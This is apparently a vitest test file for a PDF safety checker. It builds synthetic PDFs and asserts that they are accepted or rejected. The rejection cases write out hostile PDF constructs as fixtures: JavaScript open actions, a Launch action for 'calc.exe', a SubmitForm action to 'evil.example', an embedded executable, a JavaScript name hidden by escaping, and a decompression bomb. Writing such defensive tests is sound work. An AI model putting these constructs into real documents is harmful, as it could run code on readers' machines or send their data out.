import { deflateSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import { checkPdf } from "../../lib/documents/pdf/check";
import { buildPdf, firstExtraId, objectStream, textPdf } from "./pdf-fixtures";

// docs/specs/documents.md § Content checks and duplicates (RLT-60a-2), on synthetic PDFs only.
const page = ["Seller disclosure statement", "Roof replaced 2019."];
const enc = new TextEncoder();
const concat = (a: Uint8Array, b: Uint8Array) => { const out = new Uint8Array(a.byteLength + b.byteLength); out.set(a); out.set(b, a.byteLength); return out; };

describe("docs/specs/documents.md · PDF checks", () => {
  it("accepts a plain text PDF and returns its canonical page text", async () => {
    expect(await checkPdf(textPdf([page, ["Page two"]]))).toEqual({ ok: true, pageCount: 2, pages: ["Seller disclosure statement\nRoof replaced 2019.", "Page two"], checkVersion: "docs-check-v1" });
    expect(await checkPdf(textPdf([page], { compress: true }))).toMatchObject({ ok: true, pageCount: 1 });
  });

  it("allows static links and keeps a textless PDF as having no text", async () => {
    const link = `<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /URI /URI (https://example.com) >> >>`;
    expect(await checkPdf(textPdf([page], { pageExtra: `/Annots [${firstExtraId(1)} 0 R]`, extraObjects: [link] }))).toMatchObject({ ok: true });
    expect(await checkPdf(textPdf([[]]))).toEqual({ ok: true, pageCount: 1, pages: [""], checkVersion: "docs-check-v1" });
  });

  it.each([
    ["document JavaScript", { catalogExtra: `/Names << /JavaScript << /Names [(a) ${firstExtraId(1)} 0 R] >> >>`, extraObjects: ["<< /S /JavaScript /JS (app.alert(1)) >>"] }],
    ["a JavaScript open action", { catalogExtra: `/OpenAction ${firstExtraId(1)} 0 R`, extraObjects: ["<< /S /JavaScript /JS (this.print()) >>"] }],
    ["a launch action", { catalogExtra: `/OpenAction << /S /Launch /F (calc.exe) >>` }],
    ["a submit-form action on a page", { pageExtra: `/AA << /O << /S /SubmitForm /F (https://evil.example) >> >>` }],
    ["an embedded file", { catalogExtra: `/Names << /EmbeddedFiles << /Names [(x.exe) ${firstExtraId(1)} 0 R] >> >>`, extraObjects: [`<< /Type /Filespec /F (x.exe) /EF << /F ${firstExtraId(1) + 1} 0 R >> >>`, { dict: "<< /Type /EmbeddedFile /Length %LENGTH% >>", stream: "MZ" }] }],
    ["XFA", { catalogExtra: `/AcroForm << /Fields [] /XFA ${firstExtraId(1)} 0 R >>`, extraObjects: [{ dict: "<< /Length %LENGTH% >>", stream: "<xdp:xdp/>" }] }],
    ["an escaped name hiding JavaScript", { catalogExtra: `/OpenAction << /S /Java#53cript /JS (1) >>` }],
    ["a remote go-to", { catalogExtra: `/OpenAction << /S /GoToR /F (other.pdf) /D [0 /Fit] >>` }],
  ])("refuses %s as active content", async (_, options) => {
    expect(await checkPdf(textPdf([page], options))).toEqual({ ok: false, code: "active_content" });
  });

  it("finds JavaScript hidden in a compressed object stream", async () => {
    const id = firstExtraId(1);
    const pdf = textPdf([page], { catalogExtra: `/OpenAction ${id + 1} 0 R`, extraObjects: [objectStream([{ id: id + 1, body: "<< /S /JavaScript /JS (app.alert(1)) >>" }])] });
    expect(await checkPdf(pdf)).toEqual({ ok: false, code: "active_content" });
  });

  it("refuses encryption, extra bytes after the end, a non-PDF, a truncated file and corrupt structure", async () => {
    expect(await checkPdf(textPdf([page], { trailer: `/Encrypt << /Filter /Standard /V 1 /R 2 /O (x) /U (x) /P -4 >>` }))).toEqual({ ok: false, code: "encrypted" });
    expect(await checkPdf(textPdf([page], { tail: "PK\u0003\u0004 appended archive" }))).toEqual({ ok: false, code: "trailing_data" });
    expect(await checkPdf(enc.encode("PK\u0003\u0004 not a pdf"))).toEqual({ ok: false, code: "not_pdf" });
    const whole = textPdf([page]);
    expect(await checkPdf(whole.subarray(0, Math.floor(whole.byteLength / 2)))).toMatchObject({ ok: false });
    expect(await checkPdf(concat(enc.encode("%PDF-1.7\n"), enc.encode("garbage garbage\n%%EOF\n")))).toMatchObject({ ok: false });
  });

  it("refuses more than 200 pages, a decompression bomb, and a filter it can't decode", async () => {
    expect(await checkPdf(textPdf(Array.from({ length: 201 }, () => ["p"])))).toEqual({ ok: false, code: "page_limit" });
    const bomb = { dict: "<< /Length %LENGTH% /Filter /FlateDecode >>", stream: deflateSync(Buffer.alloc(65 * 1024 * 1024)) };
    expect(await checkPdf(textPdf([page], { extraObjects: [bomb] }))).toEqual({ ok: false, code: "resource_limit" });
    expect(await checkPdf(textPdf([page], { extraObjects: [{ dict: "<< /Length %LENGTH% /Filter /LZWDecode >>", stream: "x" }] }))).toEqual({ ok: false, code: "uncheckable" });
  }, 60_000);

  it("stops a check that runs past its time limit", async () => {
    expect(await checkPdf(textPdf(Array.from({ length: 150 }, () => page)), { timeoutMs: 1 })).toEqual({ ok: false, code: "resource_limit" });
  });

  it("refuses nesting deeper than 100", async () => {
    const deep = "[".repeat(101) + "]".repeat(101);
    expect(await checkPdf(buildPdf(["<< /Type /Catalog /Pages 2 0 R >>", "<< /Type /Pages /Kids [] /Count 0 >>", deep]))).toEqual({ ok: false, code: "resource_limit" });
  });
});
